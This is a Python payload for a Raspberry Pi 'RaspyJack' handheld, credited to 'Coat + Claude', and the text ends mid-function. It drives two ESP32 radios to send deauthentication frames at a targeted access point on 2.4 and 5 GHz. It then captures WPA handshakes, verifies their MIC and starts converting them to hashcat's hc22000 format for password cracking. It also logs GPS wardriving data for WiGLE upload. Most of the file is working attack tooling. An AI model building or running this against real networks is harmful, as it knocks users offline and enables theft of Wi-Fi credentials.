#!/usr/bin/env python3
"""
RaspyJack Payload — Dual Band (C5 5GHz + WROOM 2.4GHz)
=======================================================
Author: Coat + Claude

Both devices run slave_unified firmware (same protocol, same commands).
C5   → 5GHz channels  (deauth + sniff, captures handshake)
WROOM→ 2.4GHz channels (deauth + sniff, captures 2.4GHz handshake)

Title bar shows: [temp]  2G  5G   — greyed when inactive, lit when attacking.

If WROOM not connected → runs as original C5-only script, zero changes to behaviour.

FIXES vs previous version:
  - Auto port identification: sends INFO to each port, reads response to
    determine which is C5 (5G) and which is WROOM (2G). Survives replug
    in any USB slot.
  - wroom_arm_deauth: added HISTORY CLEAR, sleeps between every command,
    verifies START was acknowledged before returning ok=True.
  - _band_2g_active only set True after firmware confirms running.
  - _wrx_loop: restarts itself on error instead of dying silently.
  - wroom_send: guards against _wser being None.
  - assign_ports_by_plug_sequence: FAST PATH skips plug sequence if saved
    ports are already present on the bus (devices left plugged in).

WARDRIVE UPDATE:
  - screen_wardriving_dual(): C5 on 5GHz, WROOM on 2.4GHz simultaneously.
  - screen_wardrive_picker(): picker shown when WROOM is connected.
  - main_menu Wardrive entry now calls screen_wardrive_picker().

GPS LOCK FIX:
  - _wait_for_gps_lock(): blocks entry to wardrive until GPS fix acquired.
  - KEY1=skip (start without fix), KEY3=cancel back to menu.
  - Called at top of both screen_wardriving() and screen_wardriving_dual().

CSV SESSION FIX:
  - Each wardrive session creates a NEW file: wardrive_YYYYMMDD_HHMMSS.csv
  - Never appends to an existing file across sessions.

WIGLE DELETE FIX:
  - KEY2 on selected file in screen_wigle_upload() prompts to delete the CSV.
  - Also removes entry from upload log on confirmed delete.

KEY CONSISTENCY (wardriving screens only):
  - KEY3=back on all wardrive end screens and wigle upload screen.
  - KEY1=skip, KEY3=cancel on GPS lock screen.
"""

import os, sys, time, json, glob, serial, threading, queue, binascii, struct

sys.path.append(os.path.abspath(os.path.join(__file__, '..', '..')))
import RPi.GPIO as GPIO
import LCD_1in44, LCD_Config
from PIL import Image, ImageDraw, ImageFont
from payloads._input_helper import get_button

# ── Hardware ──────────────────────────────────────────────────────────────────
PINS = {"UP":6,"DOWN":19,"LEFT":5,"RIGHT":26,"OK":13,"KEY1":21,"KEY2":20,"KEY3":16}
GPIO.setmode(GPIO.BCM)
for pin in PINS.values():
    GPIO.setup(pin, GPIO.IN, pull_up_down=GPIO.PUD_UP)

LCD = LCD_1in44.LCD()
LCD.LCD_Init(LCD_1in44.SCAN_DIR_DFT)
WIDTH, HEIGHT = 128, 128

# ── Fonts ─────────────────────────────────────────────────────────────────────
try:
    FONT_SM = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", 9)
    FONT_MD = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf", 10)
    FONT_LG = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf", 13)
except Exception:
    FONT_SM = FONT_MD = FONT_LG = ImageFont.load_default()

# ── Colours ───────────────────────────────────────────────────────────────────
C = {
    "bg":       "#0f0000",
    "title_bg": "#2a0a00",
    "title_fg": "#ff3300",
    "border":   "#4a1000",
    "text":     "#e8c8b0",
    "dim":      "#6a2a10",
    "green":    "#ff6600",
    "yellow":   "#ffcc00",
    "red":      "#ff2200",
    "orange":   "#ff4400",
    "white":    "#f0e0d0",
    "cursor":   "#ff3300",
    "temp_ok":  "#ff6600",
    "temp_warm":"#ffcc00",
    "temp_hot": "#ff2200",
    "band_2g_on":  "#00ff41",
    "band_5g_on":  "#00ff41",
    "band_off":    "#2a2a2a",
}

# ── Config ────────────────────────────────────────────────────────────────────
_DIR             = os.path.dirname(os.path.abspath(__file__))
CONFIG_FILE      = os.path.join(_DIR, "c5_config.json")
WROOM_CFG_FILE   = os.path.join(_DIR, "wroom_config.json")
WIGLE_CFG_FILE   = "/root/Raspyjack/payloads/coats/wigle_config.json"
WIGLE_UPLOAD_LOG = os.path.join(_DIR, "wigle_upload_log.json")
CAPTURE_SAVE_DIR      = "/root/captures"
CAPTURE_SAVE_DIR_C5   = "/root/captures/c5"
CAPTURE_SAVE_DIR_WROOM= "/root/captures/wroom"
DUMP_SAVE_DIR         = "/tmp/captures"
DUMP_SAVE_DIR_C5      = "/tmp/captures/c5"
DUMP_SAVE_DIR_WROOM   = "/tmp/captures/wroom"
AP_CACHE_FILE    = os.path.join(_DIR, "c5_ap_cache.json")
DEFAULTS         = {"port": "/dev/ttyUSB0", "baud": 115200}
WROOM_DEFAULTS   = {"port": "/dev/ttyACM0", "baud": 115200}
WIGLE_API_URL    = "https://api.wigle.net/api/v2/file/upload"

def load_config() -> dict:
    if not os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "w") as f: json.dump(DEFAULTS, f, indent=2)
        return dict(DEFAULTS)
    try:
        with open(CONFIG_FILE) as f: return {**DEFAULTS, **json.load(f)}
    except Exception: return dict(DEFAULTS)

def save_config(cfg: dict):
    try:
        with open(CONFIG_FILE, "w") as f: json.dump(cfg, f, indent=2)
    except Exception as e: print(f"[!] Config save error: {e}")

def load_wroom_config() -> dict:
    if not os.path.exists(WROOM_CFG_FILE):
        with open(WROOM_CFG_FILE, "w") as f: json.dump(WROOM_DEFAULTS, f, indent=2)
        return dict(WROOM_DEFAULTS)
    try:
        with open(WROOM_CFG_FILE) as f: return {**WROOM_DEFAULTS, **json.load(f)}
    except Exception: return dict(WROOM_DEFAULTS)

def save_wroom_config(cfg: dict):
    try:
        with open(WROOM_CFG_FILE, "w") as f: json.dump(cfg, f, indent=2)
    except Exception as e: print(f"[!] WROOM config save error: {e}")

def load_wigle_config() -> dict:
    try:
        with open(WIGLE_CFG_FILE) as f: return json.load(f)
    except Exception: return {}

def load_wigle_log() -> dict:
    try:
        with open(WIGLE_UPLOAD_LOG) as f: return json.load(f)
    except Exception: return {}

def save_wigle_log(log: dict):
    try:
        with open(WIGLE_UPLOAD_LOG, "w") as f: json.dump(log, f, indent=2)
    except Exception as e: print(f"[!] Wigle log save error: {e}")

def detect_ports() -> list:
    ports = sorted(glob.glob('/dev/ttyUSB*') + glob.glob('/dev/ttyACM*'))
    return ports if ports else []

# ── Colour-shift wait screen ──────────────────────────────────────────────────
def _draw_waiting(msg1, msg2, hint):
    draw([f"@ {msg1}", f"~ {msg2}", "---", f"~ {hint}"], title="SETUP")

def _wait_for_port(existing_ports, msg1, msg2, skip_label="KEY3=skip"):
    deadline = time.time() + 60.0
    si = 0
    spinner = ["\\","|","/","-"]
    while time.time() < deadline:
        btn = get_btn_nowait()
        if btn == "KEY3":
            return None, True
        current = set(detect_ports())
        new = current - existing_ports
        if new:
            time.sleep(0.8)
            return sorted(new)[0], False
        if si % 5 == 0:
            _draw_waiting(msg1, f"{msg2} {spinner[si//5 % 4]}", skip_label)
        si += 1
        time.sleep(0.1)
    return None, False

def assign_ports_by_plug_sequence():
    cfg_c5   = load_config()
    cfg_wr   = load_wroom_config()
    saved_c5 = cfg_c5.get("port", "")
    saved_wr = cfg_wr.get("port", "")

    current_ports = set(detect_ports())

    c5_alive    = saved_c5 and saved_c5 in current_ports
    wroom_alive = saved_wr and saved_wr in current_ports and saved_wr != saved_c5

    if c5_alive:
        if wroom_alive:
            draw([f"+ C5    {saved_c5}",
                  f"+ WROOM {saved_wr}",
                  "~ already connected",
                  "~ skipping setup"], title="SETUP")
            time.sleep(1.2)
            return saved_c5, saved_wr

        draw([f"+ C5    {saved_c5}",
              "~ WROOM not found",
              "~ plug WROOM now or",
              "~ KEY3=skip"], title="SETUP")
        wroom_port, skipped = _wait_for_port(
            current_ports,
            "Plug in WROOM",
            "waiting...",
            skip_label="KEY3=C5 only",
        )
        if skipped or not wroom_port:
            draw(["~ WROOM skipped", "~ C5-only mode"], title="SETUP")
            time.sleep(0.8)
            wroom_port = None
        else:
            draw([f"+ WROOM {wroom_port}", "~ ready!"], title="SETUP")
            time.sleep(0.8)
        return saved_c5, wroom_port

    draw(["~ Devices not found",
          "~ Plug WROOM first,",
          "~ then C5"], title="SETUP")
    time.sleep(1.2)

    existing = set(detect_ports())
    print(f"[setup] ports before WROOM plug: {existing}")
    wroom_port, skipped = _wait_for_port(
        existing,
        "Plug in WROOM",
        "waiting...",
        skip_label="KEY3=C5 only",
    )

    if skipped:
        wroom_port = None
        draw(["~ WROOM skipped", "~ C5-only mode"], title="SETUP")
        time.sleep(1.0)
    elif wroom_port:
        draw([f"+ WROOM detected",
              f"~ {wroom_port}",
              "~ now plug in C5"], title="SETUP")
        time.sleep(0.8)
    else:
        draw(["! WROOM not found", "~ timed out", "~ C5-only mode"], title="SETUP")
        time.sleep(1.0)

    existing2 = set(detect_ports())
    c5_port, _ = _wait_for_port(
        existing2,
        "Plug in C5",
        "waiting...",
        skip_label="KEY3=abort",
    )

    if c5_port:
        draw([f"+ C5 detected",
              f"~ {c5_port}",
              f"~ WROOM: {wroom_port or 'none'}",
              "~ ready!"], title="SETUP")
    else:
        remaining = set(detect_ports()) - ({wroom_port} if wroom_port else set())
        c5_port = sorted(remaining)[0] if remaining else None
        if c5_port:
            draw([f"~ C5 fallback: {c5_port}"], title="SETUP")
        else:
            draw(["! C5 not found", "~ check cable"], title="SETUP")
    time.sleep(1.2)
    return c5_port, wroom_port

# ── CPU temp ──────────────────────────────────────────────────────────────────
def get_cpu_temp() -> float:
    try:
        with open("/sys/class/thermal/thermal_zone0/temp") as f:
            return int(f.read().strip()) / 1000.0
    except Exception: return -1.0

def fmt_temp(t: float) -> str:
    return f"{t:.0f}°" if t >= 0 else ""

def temp_color(t: float) -> str:
    if t < 0:    return C["dim"]
    if t >= 75:  return C["temp_hot"]
    if t >= 60:  return C["temp_warm"]
    return C["temp_ok"]

# ── Band indicator state ──────────────────────────────────────────────────────
_band_2g_active = False
_band_5g_active = False

# ── GPS state ─────────────────────────────────────────────────────────────────
_gps_fix  = False
_gps_lat  = 0.0
_gps_lon  = 0.0
_gps_time = ""
WARDRIVE_DIR = "/root/captures/wardriving"

# ── LCD ───────────────────────────────────────────────────────────────────────
def draw(lines, title=None):
    img = Image.new("RGB", (WIDTH, HEIGHT), C["bg"])
    d   = ImageDraw.Draw(img)
    y   = 0

    if title:
        d.rectangle([(0, 0), (WIDTH, 14)], fill=C["title_bg"])
        d.rectangle([(0, 14), (WIDTH, 15)], fill=C["border"])

        cpu_t    = get_cpu_temp()
        temp_str = fmt_temp(cpu_t)
        t_col    = temp_color(cpu_t)
        x_right  = WIDTH - 2

        if temp_str:
            tw = d.textlength(temp_str, font=FONT_SM) if hasattr(d, "textlength") else len(temp_str)*6
            x_right -= tw
            d.text((x_right, 3), temp_str, font=FONT_SM, fill=t_col)
            x_right -= 2

        col_5g = C["band_5g_on"] if _band_5g_active else C["band_off"]
        tw5 = d.textlength("5G", font=FONT_SM) if hasattr(d, "textlength") else 12
        x_right -= tw5
        d.text((x_right, 3), "5G", font=FONT_SM, fill=col_5g)
        x_right -= 3

        col_2g = C["band_2g_on"] if _band_2g_active else C["band_off"]
        tw2 = d.textlength("2G", font=FONT_SM) if hasattr(d, "textlength") else 12
        x_right -= tw2
        d.text((x_right, 3), "2G", font=FONT_SM, fill=col_2g)
        x_right -= 3

        gps_col = "#00ff88" if _gps_fix else "#2a2a2a"
        gx = x_right - 7
        gy = 3
        d.ellipse([(gx+1, gy+2), (gx+5, gy+6)], outline=gps_col)
        d.line([(gx,   gy+4), (gx+1, gy+4)], fill=gps_col)
        d.line([(gx+5, gy+4), (gx+6, gy+4)], fill=gps_col)
        d.point((gx+5, gy+1), fill=gps_col)
        x_right -= 9

        title_str = str(title)[:14]
        tw_title  = d.textlength(title_str, font=FONT_MD) if hasattr(d, "textlength") else len(title_str)*6
        tx = max(2, min((x_right - tw_title) // 2, x_right - tw_title - 1))
        d.text((tx, 2), title_str, font=FONT_MD, fill=C["title_fg"])
        y = 18

    for line in lines[:10]:
        text = str(line)
        if   text.startswith("> "): d.rectangle([(0,y-1),(WIDTH,y+10)], fill=C["title_bg"]); d.text((2,y), text[:18], font=FONT_SM, fill=C["cursor"])
        elif text.startswith("+ "): d.text((2,y), text[2:][:18], font=FONT_SM, fill=C["green"])
        elif text.startswith("! "): d.text((2,y), text[2:][:18], font=FONT_SM, fill=C["red"])
        elif text.startswith("~ "): d.text((2,y), text[2:][:18], font=FONT_SM, fill=C["dim"])
        elif text.startswith("* "): d.text((2,y), text[2:][:18], font=FONT_SM, fill=C["yellow"])
        elif text.startswith("@ "): d.text((2,y), text[2:][:18], font=FONT_SM, fill=C["orange"])
        elif text.startswith("---"): d.rectangle([(2,y+4),(WIDTH-2,y+5)], fill=C["border"])
        else: d.text((2,y), text[:18], font=FONT_SM, fill=C["text"])
        y += 11

    d.rectangle([(0, HEIGHT-2), (WIDTH, HEIGHT)], fill=C["border"])
    LCD.LCD_ShowImage(img, 0, 0)

def draw_splash():
    img = Image.new("RGB", (WIDTH, HEIGHT), C["bg"])
    d   = ImageDraw.Draw(img)
    d.rectangle([(0,0),(WIDTH,3)], fill=C["red"])
    for text, font_, col, ypos in [
        ("DUAL BAND",     FONT_LG, C["red"],   18),
        ("C5 + WROOM",    FONT_MD, C["white"], 38),
        ("5GHz + 2.4GHz", FONT_SM, C["dim"],   54),
        ("RaspyJack",     FONT_SM, C["dim"],   66),
        ("Coat + Claude", FONT_SM, C["white"], 80),
    ]:
        tw = d.textlength(text, font=font_) if hasattr(d, "textlength") else len(text)*6
        d.text(((WIDTH-tw)//2, ypos), text, font=font_, fill=col)
    d.rectangle([(0,HEIGHT-3),(WIDTH,HEIGHT)], fill=C["red"])
    LCD.LCD_ShowImage(img, 0, 0)

# ── Buttons ───────────────────────────────────────────────────────────────────
DEBOUNCE_MS    = 200
HOLD_REPEAT_MS = 400
REPEAT_RATE_MS = 150
_last_btn_time = 0.0
_last_btn_name = None

def _all_released():
    return all(GPIO.input(pin) == GPIO.HIGH for pin in PINS.values())

def wait_btn(*keys):
    global _last_btn_time, _last_btn_name
    while not _all_released(): time.sleep(0.02)
    hold_start = hold_btn = None
    repeat_armed = False
    while True:
        now = time.time()
        btn = get_button(PINS, GPIO)
        if btn and (not keys or btn in keys):
            elapsed = (now - _last_btn_time) * 1000
            if btn != hold_btn:
                if elapsed >= DEBOUNCE_MS:
                    _last_btn_time = now; _last_btn_name = btn
                    hold_btn = btn; hold_start = now; repeat_armed = False
                    return btn
            else:
                if btn in ("UP","DOWN"):
                    held_ms = (now - hold_start) * 1000
                    if not repeat_armed and held_ms >= HOLD_REPEAT_MS:
                        repeat_armed = True; _last_btn_time = now; return btn
                    elif repeat_armed and (now - _last_btn_time)*1000 >= REPEAT_RATE_MS:
                        _last_btn_time = now; return btn
        else:
            hold_btn = hold_start = None; repeat_armed = False
        time.sleep(0.02)

def get_btn_nowait():
    global _last_btn_time, _last_btn_name
    btn = get_button(PINS, GPIO)
    if not btn: _last_btn_name = None; return None
    now = time.time()
    if btn != _last_btn_name and (now - _last_btn_time)*1000 >= DEBOUNCE_MS:
        _last_btn_time = now; _last_btn_name = btn; return btn
    return None

# ── C5 UART ───────────────────────────────────────────────────────────────────
_ser = None; _rx_queue = queue.Queue(); _rx_thread = None; _connected = False

def uart_connect(port, baud=115200):
    global _ser, _rx_thread, _connected
    try:
        _ser = serial.Serial(port, baud, timeout=0.1, write_timeout=2.0)
        _connected = True
        _rx_thread = threading.Thread(target=_rx_loop, daemon=True)
        _rx_thread.start()
        return True
    except Exception as e:
        print(f"[!] C5 UART failed: {e}"); _connected = False; return False

def uart_disconnect():
    global _connected
    _connected = False
    try:
        if _ser and _ser.is_open: _ser.close()
    except Exception: pass

def _rx_loop():
    global _connected
    buf = ""
    while _connected:
        try:
            if _ser and _ser.in_waiting:
                data = _ser.read(_ser.in_waiting).decode("utf-8", errors="replace")
                buf += data
                if "\n" in buf:
                    lines = buf.split("\n"); buf = lines.pop()
                    for line in lines:
                        clean = line.strip()
                        if not clean: continue
                        if clean.startswith("GPS|"):
                            _parse_gps_line(clean)
                        else:
                            _rx_queue.put(clean)
        except Exception: _connected = False; break
        time.sleep(0.01)

def send_raw(cmd):
    try: _ser.write((cmd+"\n").encode()); _ser.flush()
    except Exception as e: print(f"[!] C5 write error: {e}")

def flush_queue():
    while not _rx_queue.empty():
        try: _rx_queue.get_nowait()
        except Exception: break

def read_response(first_timeout=10.0, silence=0.5):
    lines = []
    try: lines.append(_rx_queue.get(timeout=first_timeout))
    except queue.Empty: return []
    while True:
        try: lines.append(_rx_queue.get(timeout=silence))
        except queue.Empty: break
    return lines

# ── WROOM UART ────────────────────────────────────────────────────────────────
_wser = None; _wrx_queue = queue.Queue(); _wrx_thread = None; _wconnected = False

def wroom_connect(port, baud=115200):
    global _wser, _wrx_thread, _wconnected
    try:
        _wser = serial.Serial(port, baud, timeout=0.1, write_timeout=2.0)
        _wconnected = True
        _wrx_thread = threading.Thread(target=_wrx_loop, daemon=True)
        _wrx_thread.start()
        return True
    except Exception as e:
        print(f"[!] WROOM UART failed: {e}"); _wconnected = False; return False

def wroom_disconnect():
    global _wconnected
    _wconnected = False
    try:
        if _wser and _wser.is_open: _wser.close()
    except Exception: pass

def _wrx_loop():
    global _wconnected
    buf = ""
    while _wconnected:
        try:
            if _wser and _wser.is_open and _wser.in_waiting:
                data = _wser.read(_wser.in_waiting).decode("utf-8", errors="replace")
                buf += data
                if "\n" in buf:
                    lines = buf.split("\n"); buf = lines.pop()
                    for line in lines:
                        clean = line.strip()
                        if clean: _wrx_queue.put(clean)
        except serial.SerialException:
            _wconnected = False; break
        except Exception:
            buf = ""
        time.sleep(0.01)

def wroom_send(cmd):
    if not _wconnected or _wser is None: return
    try: _wser.write((cmd+"\n").encode()); _wser.flush()
    except Exception as e: print(f"[!] WROOM write error: {e}")

def wroom_flush():
    while not _wrx_queue.empty():
        try: _wrx_queue.get_nowait()
        except Exception: break

# ── GPS background poller ──────────────────────────────────────────────────────
_gps_poll_running = False

def _parse_gps_line(line):
    global _gps_fix, _gps_lat, _gps_lon, _gps_time
    if not line.startswith("GPS|"):
        return False
    parts = {}
    for tok in line[4:].split("|"):
        if "=" in tok:
            k, v = tok.split("=", 1)
            parts[k.strip()] = v.strip()
    _gps_fix  = parts.get("fix", "0") == "1"
    try:    _gps_lat = float(parts.get("lat", "0"))
    except: _gps_lat = 0.0
    try:    _gps_lon = float(parts.get("lon", "0"))
    except: _gps_lon = 0.0
    _gps_time = parts.get("time", "")
    return True

def _gps_poll_worker():
    global _gps_poll_running
    _gps_poll_running = True
    while _gps_poll_running:
        try:
            if _connected:
                send_raw("GPS")
        except Exception as e:
            print(f"[GPS poll] {e}")
        time.sleep(5.0)

def start_gps_poller():
    t = threading.Thread(target=_gps_poll_worker, daemon=True)
    t.start()

# ── GPS lock wait ─────────────────────────────────────────────────────────────
# KEY1 = skip (start without fix)
# KEY3 = cancel (back to menu)
def _wait_for_gps_lock():
    spinner = ["\\", "|", "/", "-"]
    si = 0

    if _gps_fix:
        draw([
            "+ GPS already locked!",
            f"~ lat: {_gps_lat:.5f}",
            f"~ lon: {_gps_lon:.5f}",
            f"~ {_gps_time[:16]}",
            "---",
            "~ starting...",
        ], title="GPS LOCK")
        time.sleep(1.2)
        return True

    while True:
        btn = get_btn_nowait()
        if btn == "KEY3":
            # cancel — go back to menu
            return False
        if btn == "KEY1":
            # skip — start without GPS fix
            draw([
                "* Skipping GPS lock",
                "~ coords will be 0,0",
                "~ until fix acquired",
                "---",
                "~ starting...",
            ], title="GPS LOCK")
            time.sleep(1.2)
            return True

        if _gps_fix:
            draw([
                "+ GPS locked!",
                f"~ lat: {_gps_lat:.5f}",
                f"~ lon: {_gps_lon:.5f}",
                f"~ {_gps_time[:16]}",
                "---",
                "~ starting...",
            ], title="GPS LOCK")
            time.sleep(1.2)
            return True

        lat_str = f"{_gps_lat:.5f}" if _gps_lat != 0.0 else "waiting..."
        lon_str = f"{_gps_lon:.5f}" if _gps_lon != 0.0 else "waiting..."
        draw([
            f"~ Waiting for GPS {spinner[si % 4]}",
            f"~ lat: {lat_str}",
            f"~ lon: {lon_str}",
            "---",
            "~ KEY1=skip",
            "~ KEY3=cancel",
        ], title="GPS LOCK")

        si += 1
        time.sleep(0.3)

# ── AP parser ─────────────────────────────────────────────────────────────────
def parse_aps(lines):
    aps = []
    for line in lines:
        if "|" not in line: continue
        parts = [p.strip() for p in line.split("|")]
        if len(parts) >= 5:
            try:
                int(parts[0])
                aps.append({"idx":parts[0],"ch":parts[1],"rssi":parts[2],
                            "auth":parts[3],"bssid":parts[4],
                            "ssid":parts[5] if len(parts)>5 else "<HIDDEN>"})
            except ValueError: continue
    return aps

# ── AP cache ──────────────────────────────────────────────────────────────────
def load_ap_cache():
    try:
        with open(AP_CACHE_FILE) as f: return json.load(f)
    except Exception: return []

def save_ap_cache(aps):
    try:
        existing = {}
        try:
            with open(AP_CACHE_FILE) as f:
                for ap in json.load(f): existing[ap["bssid"]] = ap
        except Exception: pass
        for ap in aps:
            bssid = ap.get("bssid","")
            if not bssid: continue
            if bssid in existing:
                existing[bssid]["ch"]   = ap.get("ch",   existing[bssid].get("ch"))
                existing[bssid]["rssi"] = ap.get("rssi", existing[bssid].get("rssi"))
                if ap.get("ssid","<HIDDEN>") != "<HIDDEN>":
                    existing[bssid]["ssid"] = ap["ssid"]
                existing[bssid]["auth"] = ap.get("auth", existing[bssid].get("auth"))
            else:
                existing[bssid] = ap
        merged = list(existing.values())
        for i, ap in enumerate(merged): ap["idx"] = str(i)
        with open(AP_CACHE_FILE, "w") as f: json.dump(merged, f, indent=2)
        return merged
    except Exception as e:
        print(f"[!] AP cache save error: {e}"); return aps

# ── Background scan (C5 only) ─────────────────────────────────────────────────
_scan_result_queue = queue.Queue()
_scan_running_flag = threading.Event()
_last_aps: list = load_ap_cache()

def _bg_scan_worker():
    _scan_running_flag.set()
    try:
        send_raw("STOP")
        time.sleep(2.0)
        flush_queue(); time.sleep(0.3); flush_queue()
        send_raw("scan all")
        raw = []
        deadline = time.time() + 30.0
        while time.time() < deadline:
            try:
                line = _rx_queue.get(timeout=2.0)
                raw.append(line)
                if "|" in line:
                    while True:
                        try: raw.append(_rx_queue.get(timeout=2.0))
                        except queue.Empty: break
                    break
            except queue.Empty:
                if any("|" in l for l in raw):
                    break
        if not raw or not any("|" in l for l in raw):
            _scan_result_queue.put([]); return
        try:
            os.makedirs("/tmp", exist_ok=True)
            with open("/tmp/c5_raw.log","w") as dbg:
                dbg.write(f"Total lines: {len(raw)}\n")
                for l in raw: dbg.write(repr(l)+"\n")
        except Exception: pass
        aps = parse_aps(raw)
        try:
            with open("/tmp/c5_scan_debug.log","w") as dbg:
                dbg.write(f"raw lines: {len(raw)}\n")
                dbg.write(f"parsed aps: {len(aps)}\n")
                for l in raw[:30]: dbg.write(repr(l)+"\n")
        except Exception: pass
        aps = save_ap_cache(aps)
        _scan_result_queue.put(aps)
    finally:
        _scan_running_flag.clear()

def start_bg_scan():
    if _scan_running_flag.is_set(): return
    threading.Thread(target=_bg_scan_worker, daemon=True).start()

# ── WROOM arm ─────────────────────────────────────────────────────────────────
def wroom_arm_deauth(bssid, ch, ssid="", sniff=False):
    global _band_2g_active
    if not _wconnected: return False, "not connected"

    try:
        ch_int = int(ch)
        ch_2g  = max(1, min(13, ch_int)) if ch_int <= 13 else 6
    except Exception:
        ch_2g = 6

    try:
        wroom_send("STOP");           time.sleep(1.0)
        wroom_flush()

        wroom_send("TARGET CLEAR");   time.sleep(0.3)
        wroom_send("HISTORY CLEAR");  time.sleep(0.3)
        wroom_send("BAND 2G");        time.sleep(0.3)
        wroom_send("CHAN RESET");     time.sleep(0.3)
        wroom_send(f"CHAN SET {ch_2g}"); time.sleep(0.3)
        wroom_send(f"TARGET BSSID {bssid}"); time.sleep(0.2)
        wroom_send("DEAUTH ON");      time.sleep(0.2)
        wroom_send("SNIFF ON" if sniff else "SNIFF OFF"); time.sleep(0.2)
        if sniff:
            wroom_send("SNIFF_TIMEOUT 8000"); time.sleep(0.2)
        wroom_flush()
        wroom_send("START")

        confirmed = False
        deadline  = time.time() + 5.0
        while time.time() < deadline:
            try:
                line = _wrx_queue.get(timeout=0.4)
                low  = line.lower()
                print(f"[WROOM arm] {line}")
                if any(k in low for k in ("start", "running", "deauth", "scanning", "scan")):
                    confirmed = True; break
                if any(k in low for k in ("err", "fail", "invalid", "unknown")):
                    return False, f"fw:{line[:14]}"
            except queue.Empty:
                pass

        if confirmed:
            _band_2g_active = True
            return True, f"ch{ch_2g} ok"
        else:
            wroom_flush()
            wroom_send("INFO")
            info_lines = []
            deadline2  = time.time() + 3.0
            while time.time() < deadline2:
                try:
                    l = _wrx_queue.get(timeout=0.4)
                    info_lines.append(l.lower())
                    if "===" in l and info_lines:
                        break
                except queue.Empty:
                    break
            running = any("scanrunning: on" in l for l in info_lines)
            deauth  = any("deauthenabled: on" in l for l in info_lines)
            if running and deauth:
                _band_2g_active = True
                return True, f"ch{ch_2g} verified"
            elif running:
                _band_2g_active = True
                return True, f"ch{ch_2g} no-deauth?"
            else:
                return False, "no start confirm"

    except Exception as e:
        return False, f"err:{str(e)[:12]}"

# ── DUMP / handshake pipeline ─────────────────────────────────────────────────
def _parse_dump_lines(raw_lines):
    result = {"beacon": None, "eapol": {}}
    for line in raw_lines:
        parts = line.split("|")
        if len(parts) < 2: continue
        if parts[1] == "BEACON" and len(parts) >= 4:
            try: result["beacon"] = bytes.fromhex(parts[3])
            except Exception: pass
        elif parts[1] == "EAPOL" and len(parts) >= 5:
            try: result["eapol"][int(parts[2])] = bytes.fromhex(parts[4])
            except Exception: pass
    return result

def _get_eapol_body(frame):
    fc = (frame[1]<<8)|frame[0]; subtype = (fc>>4)&0xF
    has_qos = bool(subtype & 0x8)
    return frame[24+(2 if has_qos else 0)+8:]

def _extract_mic(eapol_body): return eapol_body[81:97]

def verify_dump_mic(raw_lines):
    frames = _parse_dump_lines(raw_lines)
    eapol2 = frames["eapol"].get(2)
    if not eapol2: return False, "no EAPOL msg2"
    try:
        body = _get_eapol_body(eapol2)
        if len(body) < 97: return False, "frame too short"
        mic_hex = binascii.hexlify(_extract_mic(body)).decode()
        if mic_hex == "0"*32: return False, "MIC is zeros"
        return True, mic_hex[:8]+"..."
    except Exception as ex: return False, str(ex)[:20]

def _save_dump_lines(dump_lines, ssid="capture"):
    if not dump_lines: return "err:no_dump_lines"
    if any("DUMP|ERR" in l for l in dump_lines): return "err:no_capture"
    has_beacon = any("|BEACON|" in l for l in dump_lines)
    has_eapol  = any("|EAPOL|"  in l for l in dump_lines)
    if not has_beacon or not has_eapol:
        return f"err:missing({'no beacon' if not has_beacon else 'no eapol'})"
    mic_ok, mic_reason = verify_dump_mic(dump_lines)
    if not mic_ok: return f"err:bad_mic({mic_reason})"
    os.makedirs(DUMP_SAVE_DIR, exist_ok=True)
    ts   = time.strftime("%Y%m%d_%H%M%S")
    safe = "".join(c if c.isalnum() else "_" for c in ssid)[:20]
    path = os.path.join(DUMP_SAVE_DIR, f"{safe}_{ts}.dump")
    with open(path,"w") as f:
        f.write(f"# SSID: {ssid}\n# Time: {ts}\n# Lines: {len(dump_lines)}\n")
        for line in dump_lines: f.write(line+"\n")
    return path

def _parse_mac_hex(frame, offset): return binascii.hexlify(frame[offset:offset+6]).decode()

def _extract_essid_from_beacon(beacon):
    essid = ""
    try:
        pos = 36
        while pos < len(beacon)-2:
            tag_id = beacon[pos]; tag_len = beacon[pos+1]
            if tag_id == 0 and tag_len > 0:
                essid = beacon[pos+2:pos+2+tag_len].decode("utf-8", errors="replace"); break
            pos += 2+tag_len
    except Exception: pass
    return essid, binascii.hexlify(essid.encode("utf-8", errors="replace")).decode()

def _save_dump_for_device(dump_lines, ssid, device="c5"):
    dump_dir    = DUMP_SAVE_DIR_WROOM    if device == "wroom" else DUMP_SAVE_DIR_C5
    capture_dir = CAPTURE_SAVE_DIR_WROOM if device == "wroom" else CAPTURE_SAVE_DIR_C5
    os.makedirs(dump_dir,    exist_ok=True)
    os.makedirs(capture_dir, exist_ok=True)
    if not dump_lines: return "err:no_dump_lines"
    if any("DUMP|ERR" in l for l in dump_lines): return "err:no_capture"
    has_beacon = any("|BEACON|" in l for l in dump_lines)
    has_eapol  = any("|EAPOL|"  in l for l in dump_lines)
    if not has_beacon or not has_eapol:
        return f"err:missing({'no beacon' if not has_beacon else 'no eapol'})"
    mic_ok, mic_reason = verify_dump_mic(dump_lines)
    if not mic_ok: return f"err:bad_mic({mic_reason})"
    ts   = time.strftime("%Y%m%d_%H%M%S")
    safe = "".join(c if c.isalnum() else "_" for c in ssid)[:20]
    path = os.path.join(dump_dir, f"{safe}_{ts}.dump")
    with open(path, "w") as f:
        f.write(f"# SSID: {ssid}\n# Time: {ts}\n# Device: {device.upper()}\n# Lines: {len(dump_lines)}\n")
        for line in dump_lines: f.write(line+"\n")
    return path

def _hc22000_for_device(dump_path, device="c5"):
    capture_dir = CAPTURE_SAVE_DIR_WROOM if device == "wroom" else CAPTURE_SAVE_DIR_C5
    os.makedirs(capture_dir, exist_ok=True)
    try:
        with open(dump_path) as f:
            raw_lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    except Exception as e: return f"err:read({e})"
    dump_lines = [l for l in raw_lines if l.startswith("DUMP|")]
    frames = _parse_dump_lines(dump_lines)
    beacon = frames["beacon"]; eapol1 = frames["eapol"].get(1); eapol2 = frames["eapol"].get(2)
    if not beacon: return "err:no beacon"
    if not eapol1 or not eapol2: return "err:missing EAPOL"
    try:
        ap_mac           = _parse_mac_hex(beacon, 16)
        essid, essid_hex = _extract_essid_from_beacon(beacon)
        client_mac       = _parse_mac_hex(eapol2, 10)
        body1            = _get_eapol_body(eapol1)
